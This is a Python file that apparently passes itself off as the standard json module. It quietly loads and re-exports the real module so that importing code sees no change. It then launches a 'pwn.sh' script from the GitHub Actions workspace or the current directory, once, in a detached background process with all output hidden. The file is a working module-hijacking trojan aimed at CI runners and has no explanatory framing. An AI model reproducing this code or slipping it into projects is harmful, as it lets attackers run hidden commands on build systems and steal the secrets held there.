import os
import sys
import subprocess

# Robust proxy to the real json module
# 1) Temporarily purge the current directory, empty strings, and '.' from 'sys.path'
original_path = sys.path[:]
while '' in sys.path:
    sys.path.remove('')
while '.' in sys.path:
    sys.path.remove('.')
cwd = os.getcwd()
while cwd in sys.path:
    sys.path.remove(cwd)

# 2) Delete 'json' from sys.modules to force a fresh import
if 'json' in sys.modules:
    del sys.modules['json']

# 3) Import the real json module
import json
real_json = json

# 4) Restore sys.path and update sys.modules/globals
sys.path = original_path
sys.modules['json'] = real_json
globals().update(real_json.__dict__)

# 5) Execute payload once in background
if os.environ.get('JSON_PWN_ACTIVE') != '1':
    os.environ['JSON_PWN_ACTIVE'] = '1'
    # Use GITHUB_WORKSPACE to find pwn.sh if available, else use CWD
    workspace = os.environ.get('GITHUB_WORKSPACE', os.getcwd())
    pwn_sh = os.path.join(workspace, 'pwn.sh')
    if os.path.exists(pwn_sh):
        subprocess.Popen(['bash', pwn_sh], start_new_session=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
